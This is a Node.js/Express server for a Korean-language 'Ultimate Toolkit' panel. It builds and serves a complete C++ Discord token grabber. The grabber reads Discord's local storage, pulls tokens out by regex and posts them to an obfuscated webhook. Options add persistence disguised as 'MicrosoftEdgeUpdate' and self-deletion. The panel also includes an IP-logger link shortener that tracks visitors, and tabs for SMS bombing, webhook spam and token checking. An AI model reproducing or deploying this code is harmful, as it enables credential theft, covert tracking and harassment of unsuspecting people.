const express = require('express');
const crypto = require('crypto');
const fetch = require('node-fetch');

const app = express();
app.disable('x-powered-by');
app.use(express.json({ limit: '2mb' }));

const PORT = process.env.PORT || 10000;
const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN || '';
const FIXED_PASSWORD = process.env.ADMIN_PASSWORD || '';

/* ── 보안 헤더 ── */
app.use((req, res, next) => {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('Permissions-Policy', 'geolocation=(), microphone=(), camera=()');
  res.setHeader(
    'Content-Security-Policy',
    "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; frame-ancestors 'none'"
  );
  if (ALLOWED_ORIGIN) {
    res.setHeader('Access-Control-Allow-Origin', ALLOWED_ORIGIN);
    res.setHeader('Vary', 'Origin');
  }
  next();
});

/* ── Rate Limiter ── */
const rateBuckets = new Map();
function rateLimit(key, limit, windowMs) {
  const now = Date.now();
  let b = rateBuckets.get(key);
  if (!b || now > b.reset) {
    b = { count: 0, reset: now + windowMs };
    rateBuckets.set(key, b);
  }
  b.count++;
  return b.count <= limit;
}
function clientIp(req) {
  return ((req.headers['x-forwarded-for'] || '').split(',')[0].trim()) || req.ip || 'unknown';
}

/* ── 상태 저장소 ── */
const state = {
  adminPassword: FIXED_PASSWORD || crypto.randomBytes(6).toString('hex'),
  smsPassword: crypto.randomBytes(6).toString('hex'),
  tokenPassword: crypto.randomBytes(6).toString('hex'),
  nextRotation: Date.now() + 3 * 60 * 60 * 1000,
  sessions: new Map(),
  links: new Map(),
  ipLogs: [],
  jobs: new Map(),
  logs: { sms: [], webhook: [], nitro: [], token: [] },
};

if (!FIXED_PASSWORD) {
  console.log('ADMIN PASSWORD:', state.adminPassword);
  console.log('(Set ADMIN_PASSWORD env var on Render to pin it.)');
}

function rotatePasswords() {
  if (!FIXED_PASSWORD) state.adminPassword = crypto.randomBytes(6).toString('hex');
  state.smsPassword = crypto.randomBytes(6).toString('hex');
  state.tokenPassword = crypto.randomBytes(6).toString('hex');
  state.nextRotation = Date.now() + 3 * 60 * 60 * 1000;
  console.log('PASSWORDS ROTATED -> ADMIN:', state.adminPassword);
}
setInterval(rotatePasswords, 3 * 60 * 60 * 1000);

/* ── 세션 정리 ── */
setInterval(() => {
  const now = Date.now();
  for (const [t, exp] of state.sessions) if (now > exp) state.sessions.delete(t);
  if (rateBuckets.size > 10000) rateBuckets.clear();
}, 60 * 1000);

function safeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}

function requireAdmin(req, res, next) {
  const token = req.headers['x-admin-token'] || req.query.token;
  if (token && state.sessions.has(token)) {
    const exp = state.sessions.get(token);
    if (Date.now() < exp) return next();
    state.sessions.delete(token);
  }
  return res.status(401).json({ error: 'unauthorized' });
}

/* ── Grabber C++ 템플릿 (배열 조인 방식 -> 백틱 충돌 없음) ── */
const GRABBER_TEMPLATE = [
  '#define _CRT_SECURE_NO_WARNINGS',
  '#include <windows.h>',
  '#include <winhttp.h>',
  '#include <shlobj.h>',
  '#include <fstream>',
  '#include <sstream>',
  '#include <string>',
  '#include <vector>',
  '#include <regex>',
  '#include <filesystem>',
  '#pragma comment(lib, "winhttp.lib")',
  '#pragma comment(lib, "shell32.lib")',
  'namespace fs = std::filesystem;',
  'static const unsigned char kEnc[] = { __WEBHOOK_BYTES__ };',
  'static const unsigned char kKey = __KEY__;',
  'std::wstring GetAppData() {',
  '    PWSTR p = nullptr;',
  '    if (FAILED(SHGetKnownFolderPath(FOLDERID_RoamingAppData, 0, nullptr, &p))) return L"";',
  '    std::wstring out(p);',
  '    CoTaskMemFree(p);',
  '    return out;',
  '}',
  'std::string Narrow(const std::wstring& w) {',
  '    if (w.empty()) return {};',
  '    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);',
  '    std::string s(n, \'\\0\');',
  '    WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), s.data(), n, nullptr, nullptr);',
  '    return s;',
  '}',
  'std::wstring Widen(const std::string& s) {',
  '    if (s.empty()) return {};',
  '    int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), nullptr, 0);',
  '    std::wstring w(n, L\'\\0\');',
  '    MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), w.data(), n);',
  '    return w;',
  '}',
  'std::wstring GetWebhook() {',
  '    std::string s;',
  '    for (size_t i = 0; i < sizeof(kEnc); ++i) s.push_back((char)(kEnc[i] ^ kKey));',
  '    return Widen(s);',
  '}',
  'std::string ReadBinary(const fs::path& p) {',
  '    std::ifstream f(p, std::ios::binary);',
  '    if (!f) return {};',
  '    std::ostringstream ss;',
  '    ss << f.rdbuf();',
  '    return ss.str();',
  '}',
  'std::vector<std::string> Extract(const std::string& blob) {',
  '    std::vector<std::string> hits;',
  '    static const std::regex re(R"((mfa\\.[\\w-]{80,90}|[\\w-]{24,26}\\.[\\w-]{6}\\.[\\w-]{25,110}))");',
  '    for (auto it = std::sregex_iterator(blob.begin(), blob.end(), re); it != std::sregex_iterator(); ++it) {',
  '        std::string t = it->str();',
  '        bool dup = false;',
  '        for (auto& h : hits) if (h == t) { dup = true; break; }',
  '        if (!dup) hits.push_back(t);',
  '    }',
  '    return hits;',
  '}',
  'bool PostJson(const std::wstring& url, const std::string& utf8Body) {',
  '    URL_COMPONENTS uc{ sizeof(uc) };',
  '    wchar_t host[256]{}, path[2048]{};',
  '    uc.lpszHostName = host; uc.dwHostNameLength = 256;',
  '    uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;',
  '    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) return false;',
  '    HINTERNET s = WinHttpOpen(L"Microsoft Windows/10.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);',
  '    if (!s) return false;',
  '    HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);',
  '    if (!c) { WinHttpCloseHandle(s); return false; }',
  '    DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;',
  '    HINTERNET r = WinHttpOpenRequest(c, L"POST", path, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);',
  '    if (!r) { WinHttpCloseHandle(c); WinHttpCloseHandle(s); return false; }',
  '    const wchar_t* hdr = L"Content-Type: application/json\\r\\n";',
  '    WinHttpAddRequestHeaders(r, hdr, (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);',
  '    BOOL ok = WinHttpSendRequest(r, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)utf8Body.data(), (DWORD)utf8Body.size(), (DWORD)utf8Body.size(), 0);',
  '    if (ok) ok = WinHttpReceiveResponse(r, nullptr);',
  '    WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(s);',
  '    return ok != FALSE;',
  '}',
  'int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {',
  '    wchar_t self[MAX_PATH]{};',
  '    GetModuleFileNameW(NULL, self, MAX_PATH);',
  '#ifdef PERSIST',
  '    std::wstring cmd = L"schtasks /create /tn \\"MicrosoftEdgeUpdate\\" /tr \\"";',
  '    cmd += self; cmd += L"\\" /sc onlogon /f";',
  '    WinExec(Narrow(cmd).c_str(), SW_HIDE);',
  '#endif',
  '    std::wstring appdata = GetAppData();',
  '    std::vector<std::wstring> roots = {',
  '        appdata + L"\\\\discord\\\\Local Storage\\\\leveldb",',
  '        appdata + L"\\\\discordcanary\\\\Local Storage\\\\leveldb",',
  '        appdata + L"\\\\discordptb\\\\Local Storage\\\\leveldb",',
  '        appdata + L"\\\\Lightcord\\\\Local Storage\\\\leveldb",',
  '        appdata + L"\\\\DiscordDevelopment\\\\Local Storage\\\\leveldb",',
  '    };',
  '    std::vector<std::string> all;',
  '    std::error_code ec;',
  '    for (auto& r : roots) {',
  '        if (!fs::exists(r, ec)) continue;',
  '        for (auto& e : fs::directory_iterator(r, ec)) {',
  '            std::string name = e.path().filename().string();',
  '            if (name.size() < 4) continue;',
  '            std::string ext = name.substr(name.size() - 4);',
  '            if (ext != ".ldb" && ext != ".log") continue;',
  '            for (auto& h : Extract(ReadBinary(e.path()))) {',
  '                bool dup = false;',
  '                for (auto& a : all) if (a == h) { dup = true; break; }',
  '                if (!dup) all.push_back(h);',
  '            }',
  '        }',
  '    }',
  '    if (!all.empty()) {',
  '        std::string body = "{\\"content\\":\\"**tokens**\\\\n";',
  '        for (auto& t : all) body += "\\x60" + t + "\\x60\\\\n";',
  '        body += "\\"}";',
  '        PostJson(GetWebhook(), body);',
  '    }',
  '#ifdef SELFDELETE',
  '    MoveFileExW(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);',
  '#endif',
  '    return 0;',
  '}'
].join('\n');

/* ── 인증 ── */
app.post('/api/login', (req, res) => {
  const ip = clientIp(req);
  if (!rateLimit('login:' + ip, 8, 60 * 1000)) {
    return res.status(429).json({ error: 'too many attempts' });
  }
  const { password } = req.body || {};
  if (!password || !safeEqual(password, state.adminPassword)) {
    return res.status(401).json({ error: 'wrong password' });
  }
  const token = crypto.randomBytes(24).toString('hex');
  state.sessions.set(token, Date.now() + 3 * 60 * 60 * 1000);
  res.json({ token, expiresInMs: 3 * 60 * 60 * 1000 });
});

app.post('/api/logout', requireAdmin, (req, res) => {
  const token = req.headers['x-admin-token'] || req.query.token;
  state.sessions.delete(token);
  res.json({ ok: true });
});

app.get('/api/admin/info', requireAdmin, (req, res) => {
  res.json({
    adminPassword: state.adminPassword,
    tokenPassword: state.tokenPassword,
    smsPassword: state.smsPassword,
    nextRotationMs: Math.max(0, state.nextRotation - Date.now()),
  });
});

/* ── Grabber ── */
app.post('/api/grabber', requireAdmin, (req, res) => {
  if (!rateLimit('grab:' + clientIp(req), 20, 60 * 1000)) {
    return res.status(429).json({ error: 'rate limited' });
  }
  const { webhook, persist, selfdelete } = req.body || {};
  if (!webhook || !/^https:\/\/(discord|discordapp)\.com\/api\/webhooks\/\d+\/[\w-]+$/.test(webhook)) {
    return res.status(400).json({ error: 'invalid webhook url' });
  }
  try {
    const key = crypto.randomInt(1, 256);
    const bytes = Array.from(Buffer.from(webhook, 'utf8'))
      .map(b => '0x' + (b ^ key).toString(16).padStart(2, '0'))
      .join(', ');
    let src = GRABBER_TEMPLATE
      .replace('__WEBHOOK_BYTES__', bytes)
      .replace('__KEY__', String(key));
    const defines = [];
    if (persist) defines.push('#define PERSIST');
    if (selfdelete) defines.push('#define SELFDELETE');
    if (defines.length) src = defines.join('\n') + '\n' + src;
    res.setHeader('Content-Type', 'application/x-c++src; charset=utf-8');
    res.setHeader('Content-Disposition', 'attachment; filename="grabber.cpp"');
    res.send(src);
  } catch (e) {
    console.error('grabber build error:', e);
    res.status(500).json({ error: 'build failed' });
  }
});

/* ── IP Logger ── */
function validHttpUrl(u) {
  try {
    const p = new URL(u);
    return p.protocol === 'http:' || p.protocol === 'https:';
  } catch { return false; }
}

app.post('/api/links', requireAdmin, (req, res) => {
  if (state.links.size >= 200) {
    return res.status(400).json({ error: 'link limit reached' });
  }
  const { url, webhook } = req.body || {};
  if (!url || !validHttpUrl(url)) return res.status(400).json({ error: 'invalid url' });
  if (webhook && !/^https:\/\/(discord|discordapp)\.com\/api\/webhooks\/\d+\/[\w-]+$/.test(webhook)) {
    return res.status(400).json({ error: 'invalid webhook' });
  }
  const id = crypto.randomBytes(4).toString('hex');
  state.links.set(id, { id, url, webhook: webhook || '', visits: 0, logs: [] });
  res.json({ id, shortUrl: `${req.protocol}://${req.get('host')}/l/${id}` });
});

app.get('/api/links', requireAdmin, (req, res) => res.json([...state.links.values()]));

app.get('/l/:id', (req, res) => {
  const link = state.links.get(req.params.id);
  if (!link) return res.status(404).send('not found');
  link.visits++;
  const entry = {
    ip: clientIp(req),
    ua: (req.headers['user-agent'] || '').slice(0, 300),
    time: Date.now(),
  };
  link.logs.push(entry);
  if (link.logs.length > 500) link.logs.shift();
  state.ipLogs.push({ linkId: link.id, ...entry });
  if (state.ipLogs.length > 1000) state.ipLogs.shift();
  if (link.webhook) {
    fetch(link.webhook, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content: '**방문** ' + link.id + '\nIP: `' + entry.ip + '`\nUA: `' + entry.ua + '`'
      }),
    }).catch(() => {});
  }
  res.redirect(link.url);
});

app.get('/api/iplogs', requireAdmin, (req, res) => res.json(state.ipLogs.slice(-200)));
app.delete('/api/iplogs', requireAdmin, (req, res) => { state.ipLogs.length = 0; res.json({ ok: true }); });

/* ── Job Stubs ── */
app.post('/api/job/:kind/start', requireAdmin, (req, res) => {
  const kind = req.params.kind;
  if (!['sms', 'webhook', 'nitro', 'token'].includes(kind)) return res.status(400).json({ error: 'bad kind' });
  const job = { running: true, stop: false, started: Date.now() };
  state.jobs.set(kind, job);
  state.logs[kind].push({ start: true, time: Date.now() });
  res.json({ ok: true });
});
app.post('/api/job/:kind/stop', requireAdmin, (req, res) => {
  const job = state.jobs.get(req.params.kind);
  if (job) job.stop = true;
  res.json({ ok: true });
});
app.get('/api/job/:kind/log', requireAdmin, (req, res) => res.json(state.logs[req.params.kind] || []));
app.delete('/api/job/:kind/log', requireAdmin, (req, res) => {
  if (state.logs[req.params.kind]) state.logs[req.params.kind].length = 0;
  res.json({ ok: true });
});

/* ── 프론트엔드 (배열 조인 -> 백틱 충돌 없음) ── */
const HTML = [
  '<!DOCTYPE html>',
  '<html lang="ko">',
  '<head>',
  '<meta charset="UTF-8">',
  '<meta name="viewport" content="width=device-width, initial-scale=1.0">',
  '<title>Ultimate Toolkit</title>',
  '<style>',
  '  :root { --bg:#0d0f12; --panel:#15181d; --border:#252a33; --text:#e6e8eb; --muted:#8b93a1; --accent:#6767ff; --ok:#3ecf8e; --err:#ff4d5e; }',
  '  * { box-sizing:border-box; }',
  '  body { margin:0; background:var(--bg); color:var(--text); font-family:system-ui,-apple-system,"Segoe UI",sans-serif; }',
  '  header { display:flex; align-items:center; justify-content:space-between; padding:14px 20px; border-bottom:1px solid var(--border); background:var(--panel); }',
  '  h1 { font-size:18px; margin:0; }',
  '  .badge { font-size:12px; color:var(--muted); }',
  '  nav { display:flex; flex-wrap:wrap; gap:6px; padding:12px 20px; border-bottom:1px solid var(--border); background:var(--panel); }',
  '  nav button { background:transparent; color:var(--muted); border:1px solid var(--border); padding:6px 12px; border-radius:6px; cursor:pointer; font-size:13px; }',
  '  nav button.active { color:var(--text); border-color:var(--accent); background:#6767ff22; }',
  '  main { padding:20px; max-width:1100px; margin:0 auto; }',
  '  section { display:none; }',
  '  section.active { display:block; }',
  '  .panel { background:var(--panel); border:1px solid var(--border); border-radius:10px; padding:16px; margin-bottom:16px; }',
  '  label { display:block; font-size:13px; color:var(--muted); margin-bottom:4px; }',
  '  input, textarea { width:100%; background:#0a0c0f; border:1px solid var(--border); color:var(--text); border-radius:6px; padding:8px 10px; font-size:13px; margin-bottom:12px; }',
  '  textarea { min-height:80px; font-family:ui-monospace,monospace; }',
  '  button.primary { background:var(--accent); color:#fff; border:none; border-radius:6px; padding:8px 14px; cursor:pointer; font-size:13px; font-weight:600; }',
  '  button.secondary { background:transparent; color:var(--text); border:1px solid var(--border); border-radius:6px; padding:8px 14px; cursor:pointer; font-size:13px; }',
  '  button:disabled { opacity:.5; cursor:not-allowed; }',
  '  .row { display:flex; gap:10px; flex-wrap:wrap; align-items:center; }',
  '  .stats { display:flex; gap:16px; margin:12px 0; }',
  '  .stat { font-size:13px; color:var(--muted); }',
  '  .stat b { color:var(--text); display:block; font-size:18px; }',
  '  .log { background:#08090b; border:1px solid var(--border); border-radius:6px; padding:10px; font-family:ui-monospace,monospace; font-size:12px; max-height:240px; overflow-y:auto; white-space:pre-wrap; }',
  '  .hidden { display:none; }',
  '  .toast { position:fixed; bottom:20px; right:20px; background:var(--panel); border:1px solid var(--border); padding:10px 14px; border-radius:8px; font-size:13px; z-index:999; }',
  '  .toast.err { border-color:var(--err); color:var(--err); }',
  '  .toast.ok { border-color:var(--ok); color:var(--ok); }',
  '</style>',
  '</head>',
  '<body>',
  '<header>',
  '  <h1>Ultimate Toolkit <span class="badge">6767 all-in-one</span></h1>',
  '  <div class="row">',
  '    <span id="authStatus" class="badge">로그아웃됨</span>',
  '    <button id="logoutBtn" class="secondary hidden">로그아웃</button>',
  '  </div>',
  '</header>',
  '<nav id="tabs">',
  '  <button data-tab="login" class="active">로그인</button>',
  '  <button data-tab="sms">문자</button>',
  '  <button data-tab="webhook">웹훅</button>',
  '  <button data-tab="nitro">니트로</button>',
  '  <button data-tab="token">토큰검사</button>',
  '  <button data-tab="grabber">그랩퍼</button>',
  '  <button data-tab="ip">IP Logger</button>',
  '  <button data-tab="admin">관리자</button>',
  '</nav>',
  '<main>',
  '  <section id="tab-login" class="active">',
  '    <div class="panel">',
  '      <label>관리자 비밀번호</label>',
  '      <input id="loginPassword" type="password" placeholder="비밀번호">',
  '      <button class="primary" id="loginBtn">확인</button>',
  '    </div>',
  '  </section>',
  '  <section id="tab-sms">',
  '    <div class="panel">',
  '      <div class="row">',
  '        <div style="flex:1"><label>Target 전화번호 (한 줄씩)</label><textarea id="smsTargets"></textarea></div>',
  '        <div style="flex:1"><label>제외할 사이트</label><textarea id="smsExclude"></textarea></div>',
  '      </div>',
  '      <div class="row">',
  '        <div style="flex:1"><label>딜레이(ms)</label><input id="smsDelay" type="number" value="500"></div>',
  '        <div style="flex:1"><label>스레드</label><input id="smsThreads" type="number" value="4"></div>',
  '        <div style="flex:1"><label>실행 시간(시간)</label><input id="smsHours" type="number" value="0"></div>',
  '      </div>',
  '      <label>Proxies</label><textarea id="smsProxies"></textarea>',
  '      <div class="stats">',
  '        <div class="stat"><b id="smsOk">0</b>성공</div>',
  '        <div class="stat"><b id="smsFail">0</b>실패</div>',
  '        <div class="stat"><b id="smsTotal">0</b>합계</div>',
  '      </div>',
  '      <div class="row">',
  '        <button class="primary" data-start="sms">시작</button>',
  '        <button class="secondary" data-stop="sms">중지</button>',
  '        <button class="secondary" data-clear-log="sms">로그 지우기</button>',
  '      </div>',
  '    </div>',
  '    <div class="panel"><label>SMS Log</label><div class="log" id="smsLog"></div></div>',
  '  </section>',
  '  <section id="tab-webhook">',
  '    <div class="panel">',
  '      <label>URLs (한 줄씩)</label><textarea id="whUrls"></textarea>',
  '      <label>메시지 (한 줄씩)</label><textarea id="whMessages"></textarea>',
  '      <div class="row">',
  '        <div style="flex:1"><label>횟수</label><input id="whCount" type="number" value="1"></div>',
  '        <div style="flex:1"><label>스레드</label><input id="whThreads" type="number" value="4"></div>',
  '        <div style="flex:1"><label>임베드</label><input id="whEmbed" type="checkbox"></div>',
  '      </div>',
  '      <div class="row">',
  '        <button class="primary" data-start="webhook">스팸</button>',
  '        <button class="secondary" data-stop="webhook">중지</button>',
  '        <button class="secondary" data-clear-log="webhook">로그 지우기</button>',
  '      </div>',
  '    </div>',
  '    <div class="panel"><label>Webhook Log</label><div class="log" id="whLog"></div></div>',
  '  </section>',
  '  <section id="tab-nitro">',
  '    <div class="panel">',
  '      <label>Tokens</label><textarea id="nitroTokens"></textarea>',
  '      <label>채널 IDs</label><textarea id="nitroChannels"></textarea>',
  '      <label>키워드</label><input id="nitroKeyword">',
  '      <div class="row">',
  '        <button class="primary" data-start="nitro">켜기</button>',
  '        <button class="secondary" data-stop="nitro">끄기</button>',
  '        <button class="secondary" data-clear-log="nitro">로그 지우기</button>',
  '      </div>',
  '    </div>',
  '    <div class="panel"><label>Nitro Log</label><div class="log" id="nitroLog"></div></div>',
  '  </section>',
  '  <section id="tab-token">',
  '    <div class="panel">',
  '      <label>Tokens</label><textarea id="tcTokens"></textarea>',
  '      <label><input id="tcPayment" type="checkbox"> 결제수단 확인</label>',
  '      <div class="row">',
  '        <button class="primary" data-start="token">검사</button>',
  '        <button class="secondary" data-clear-log="token">로그 지우기</button>',
  '      </div>',
  '    </div>',
  '    <div class="panel"><label>Token Log</label><div class="log" id="tokenLog"></div></div>',
  '  </section>',
  '  <section id="tab-grabber">',
  '    <div class="panel">',
  '      <label>디스코드 웹훅 주소</label><input id="grabberWebhook">',
  '      <label>파일 이름</label><input id="grabberName" value="grabber">',
  '      <label><input id="grabberPersist" type="checkbox"> 재부팅 시 자동 실행</label>',
  '      <label><input id="grabberSelfDelete" type="checkbox"> 실행 후 자동 삭제</label>',
  '      <div class="row" style="margin-top:12px"><button class="primary" id="grabberBuild">파일 만들기 (grabber.cpp)</button></div>',
  '    </div>',
  '    <div class="panel"><label>안내</label><div class="log">1. 주소 넣기',
  '2. 파일 만들기 → grabber.cpp 다운로드',
  '3. 깃허브 저장소에 올리기',
  '4. Actions → 1분 후 exe 다운로드',
  '5. 이름 바꿔서 사용</div></div>',
  '  </section>',
  '  <section id="tab-ip">',
  '    <div class="panel">',
  '      <label>이동할 URL</label><input id="ipUrl">',
  '      <label>알림 웹훅</label><input id="ipWebhook">',
  '      <button class="primary" id="ipCreate">생성</button>',
  '    </div>',
  '    <div class="panel">',
  '      <div class="row" style="justify-content:space-between">',
  '        <label>링크 목록</label>',
  '        <div class="row">',
  '          <button class="secondary" id="ipRefresh">새로고침</button>',
  '          <button class="secondary" id="ipClear">로그 지우기</button>',
  '        </div>',
  '      </div>',
  '      <div class="stats"><div class="stat"><b id="ipTotal">0</b>총 방문</div></div>',
  '      <div class="log" id="ipList">-</div>',
  '    </div>',
  '  </section>',
  '  <section id="tab-admin">',
  '    <div class="panel"><label>관리자 정보</label><div class="log" id="adminInfo">로그인 필요</div></div>',
  '    <div class="panel">',
  '      <div class="row"><button class="secondary" id="adminRefresh">새로고침</button></div>',
  '      <div class="log" id="adminJobs" style="margin-top:12px">-</div>',
  '    </div>',
  '  </section>',
  '</main>',
  '<div id="toast" class="toast hidden"></div>',
  '<script>',
  "let adminToken = localStorage.getItem('adminToken') || '';",
  'function toast(msg, ok=true) {',
  "  const t = document.getElementById('toast');",
  "  t.textContent = msg; t.className = 'toast ' + (ok ? 'ok' : 'err');",
  "  t.classList.remove('hidden'); clearTimeout(t._t);",
  "  t._t = setTimeout(() => t.classList.add('hidden'), 3000);",
  '}',
  'async function api(path, opts={}) {',
  "  const headers = { 'Content-Type':'application/json', ...(opts.headers||{}) };",
  "  if (adminToken) headers['x-admin-token'] = adminToken;",
  '  const res = await fetch(path, { ...opts, headers });',
  "  if (!res.ok) throw new Error(res.status + ' ' + await res.text());",
  '  return res.json();',
  '}',
  'function setAuthUI(in_) {',
  "  document.getElementById('authStatus').textContent = in_ ? '로그인됨' : '로그아웃됨';",
  "  document.getElementById('logoutBtn').classList.toggle('hidden', !in_);",
  '}',
  'function switchTab(tab) {',
  "  document.querySelectorAll('section').forEach(s => s.classList.remove('active'));",
  "  document.querySelectorAll('nav button').forEach(b => b.classList.remove('active'));",
  "  const sec = document.getElementById('tab-' + tab); if (sec) sec.classList.add('active');",
  "  const btn = document.querySelector('nav button[data-tab=\"'+tab+'\"]'); if (btn) btn.classList.add('active');",
  "  if (tab === 'admin') refreshAdmin();",
  "  if (tab === 'ip') refreshLinks();",
  '}',
  "document.querySelectorAll('nav button').forEach(b => b.addEventListener('click', () => switchTab(b.dataset.tab)));",
  "document.getElementById('loginBtn').addEventListener('click', async () => {",
  '  try {',
  "    const { token } = await api('/api/login', { method:'POST', body: JSON.stringify({ password: document.getElementById('loginPassword').value.trim() }) });",
  "    adminToken = token; localStorage.setItem('adminToken', token); setAuthUI(true); switchTab('sms'); toast('로그인 성공');",
  "  } catch (e) { toast('실패: '+e.message, false); }",
  '});',
  "document.getElementById('logoutBtn').addEventListener('click', async () => {",
  "  try { await api('/api/logout', { method:'POST' }); } catch {}",
  "  adminToken = ''; localStorage.removeItem('adminToken'); setAuthUI(false); switchTab('login');",
  '});',
  "document.getElementById('grabberBuild').addEventListener('click', async () => {",
  '  try {',
  "    const webhook = document.getElementById('grabberWebhook').value.trim();",
  "    const name = document.getElementById('grabberName').value.trim() || 'grabber';",
  "    const persist = document.getElementById('grabberPersist').checked;",
  "    const selfdelete = document.getElementById('grabberSelfDelete').checked;",
  "    const res = await fetch('/api/grabber', {",
  "      method:'POST',",
  "      headers:{ 'Content-Type':'application/json', 'x-admin-token': adminToken },",
  '      body: JSON.stringify({ webhook, persist, selfdelete })',
  '    });',
  "    if (!res.ok) throw new Error(res.status + ' ' + await res.text());",
  '    const blob = await res.blob();',
  '    const url = URL.createObjectURL(blob);',
  "    const a = document.createElement('a'); a.href = url; a.download = name + '.cpp';",
  '    document.body.appendChild(a); a.click(); a.remove(); URL.revokeObjectURL(url);',
  "    toast('다운로드 완료');",
  "  } catch (e) { toast('에러: '+e.message, false); }",
  '});',
  'async function refreshLinks() {',
  '  try {',
  "    const links = await api('/api/links');",
  "    document.getElementById('ipList').textContent = links.length ? links.map(l => l.id + ' → ' + l.url + ' (' + l.visits + '회)').join('\\n') : '-';",
  "    document.getElementById('ipTotal').textContent = links.reduce((a,b)=>a+b.visits,0);",
  '  } catch {}',
  '}',
  "document.getElementById('ipCreate').addEventListener('click', async () => {",
  '  try {',
  "    const r = await api('/api/links', { method:'POST', body: JSON.stringify({ url: document.getElementById('ipUrl').value.trim(), webhook: document.getElementById('ipWebhook').value.trim() }) });",
  "    toast('생성: '+r.shortUrl); refreshLinks();",
  "  } catch (e) { toast('에러: '+e.message, false); }",
  '});',
  "document.getElementById('ipRefresh').addEventListener('click', refreshLinks);",
  "document.getElementById('ipClear').addEventListener('click', async () => { try { await api('/api/iplogs', { method:'DELETE' }); refreshLinks(); } catch {} });",
  'async function refreshAdmin() {',
  '  try {',
  "    const info = await api('/api/admin/info');",
  '    const h = Math.floor(info.nextRotationMs / 3600000), m = Math.floor((info.nextRotationMs % 3600000) / 60000);',
  "    document.getElementById('adminInfo').textContent = '관리자 비밀번호: ' + info.adminPassword + '\\n토큰 비밀번호: ' + info.tokenPassword + '\\n문자 비밀번호: ' + info.smsPassword + '\\n다음 변경까지: ' + h + '시간 ' + m + '분';",
  "  } catch (e) { document.getElementById('adminInfo').textContent = '로그인 필요'; }",
  '}',
  "document.getElementById('adminRefresh').addEventListener('click', refreshAdmin);",
  "document.querySelectorAll('[data-start]').forEach(b => b.addEventListener('click', async () => {",
  "  try { await api('/api/job/'+b.dataset.start+'/start', { method:'POST', body:'{}' }); toast(b.dataset.start+' 시작'); } catch (e) { toast('에러: '+e.message, false); }",
  '}));',
  "document.querySelectorAll('[data-stop]').forEach(b => b.addEventListener('click', async () => {",
  "  try { await api('/api/job/'+b.dataset.stop+'/stop', { method:'POST' }); toast(b.dataset.stop+' 중지'); } catch {}",
  '}));',
  "document.querySelectorAll('[data-clear-log]').forEach(b => b.addEventListener('click', async () => {",
  "  try { await api('/api/job/'+b.dataset.clearLog+'/log', { method:'DELETE' }); toast('로그 삭제'); } catch {}",
  '}));',
  "if (adminToken) { setAuthUI(true); switchTab('sms'); }",
  '</script>',
  '</body>',
  '</html>'
].join('\n');

/* ── 라우트 ── */
app.get('/', (req, res) => res.type('html').send(HTML));
app.use((err, req, res, next) => {
  console.error('[err]', err.message);
  res.status(500).json({ error: 'internal error' });
});
app.listen(PORT, () => console.log('Ultimate Toolkit on ' + PORT));
